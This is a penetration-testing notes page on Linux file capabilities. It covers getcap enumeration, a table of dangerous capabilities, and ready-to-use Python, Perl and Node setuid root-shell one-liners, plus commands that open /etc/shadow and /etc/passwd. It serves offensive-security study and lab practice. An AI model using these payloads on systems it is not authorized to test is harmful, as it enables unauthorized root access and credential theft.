---
title: "Linux Capabilities: Enumeration and Privilege Escalation"
description: >-
  Linux capabilities privilege escalation notes for cap_setuid, cap_dac_read_search, GTFOBins, Python, Perl, Vim, tac, and tar abuse.
icon: spinner
layout:
  title:
    visible: true
---

# Capabilities

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions.

## Methodology

* Enumerate file capabilities and identify binaries with dangerous privilege bits.
* Check GTFOBins and language-specific payloads for shell, read, write, or setuid abuse.
* Prefer minimal validation commands before attempting a root shell.

## Quick Checks

```bash
getcap -r / 2>/dev/null
getcap -r /usr/bin/ 2>/dev/null
getcap -r /usr/sbin/ 2>/dev/null
getcap -r /bin/ 2>/dev/null
getcap -r /sbin/ 2>/dev/null
```

## Dangerous Capability Examples

| Capability | Why It Matters |
| --- | --- |
| `cap_setuid+ep` | Can allow a binary to switch to UID 0. |
| `cap_dac_read_search+ep` | Can bypass file read and directory search permissions. |
| `cap_dac_override+ep` | Can bypass normal file permission checks. |
| `cap_sys_admin+ep` | Very broad capability, often close to root-equivalent. |
| `cap_setgid+ep` | Can allow a binary to switch to privileged groups. |

If Python has `cap_setuid`, a minimal validation is:

```bash
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

## Language Runtime Examples

Python:

```bash
getcap -r /usr/bin/python* 2>/dev/null
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Perl:

```bash
getcap -r /usr/bin/perl* 2>/dev/null
/usr/bin/perl -e 'use POSIX (setuid); setuid(0); exec "/bin/bash";'
```

Node.js:

```bash
getcap -r /usr/bin/node* 2>/dev/null
/usr/bin/node -e 'process.setuid(0); require("child_process").spawn("/bin/bash", {stdio: [0, 1, 2]});'
```

CAP_SETGID example:

```bash
getcap -r / 2>/dev/null | grep setgid
/usr/bin/perl -e 'use POSIX (setgid); setgid(0); exec "/bin/bash";'
```

Read/write capability examples:

```bash
getcap -r / 2>/dev/null | grep dac_read_search
/usr/bin/vim /etc/shadow

getcap -r / 2>/dev/null | grep dac_override
/usr/bin/nano /etc/passwd
```

Other interpreted runtimes to review with GTFOBins when capabilities are present:

```text
ruby
php
lua
```

View process and available capabilities:

```bash
capsh --print
capsh --print | grep cap_
```

Setting capabilities requires root, but it is useful for lab reproduction:

```bash
sudo setcap cap_setuid+ep /path/to/binary
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-spinner" style="color:$primary;">:spinner:</i></h3></td><td><h4>Vim Capabilities</h4></td><td>Capabilities (Vim) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="capabilities-vim-linux-privilege-escalation.md">capabilities-vim-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-spinner" style="color:$primary;">:spinner:</i></h3></td><td><h4>Python Capabilities</h4></td><td>Python capability abuse for Linux privilege escalation through cap_setuid and GTFOBins payloads.</td><td><a href="python-capabilities/README.md">python-capabilities/</a></td></tr><tr><td><h3><i class="fa-spinner" style="color:$primary;">:spinner:</i></h3></td><td><h4>tarS Capabilities</h4></td><td>Capabilities (tarS binary) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="capabilities-tar-linux-privilege-escalation.md">capabilities-tar-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-spinner" style="color:$primary;">:spinner:</i></h3></td><td><h4>Perl Capabilities</h4></td><td>Capabilities (Perl) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="capabilities-perl-linux-privilege-escalation.md">capabilities-perl-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-spinner" style="color:$primary;">:spinner:</i></h3></td><td><h4>tac Capabilities</h4></td><td>Capabilities (tac) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="capabilities-tac-linux-privilege-escalation.md">capabilities-tac-linux-privilege-escalation.md</a></td></tr></tbody></table>
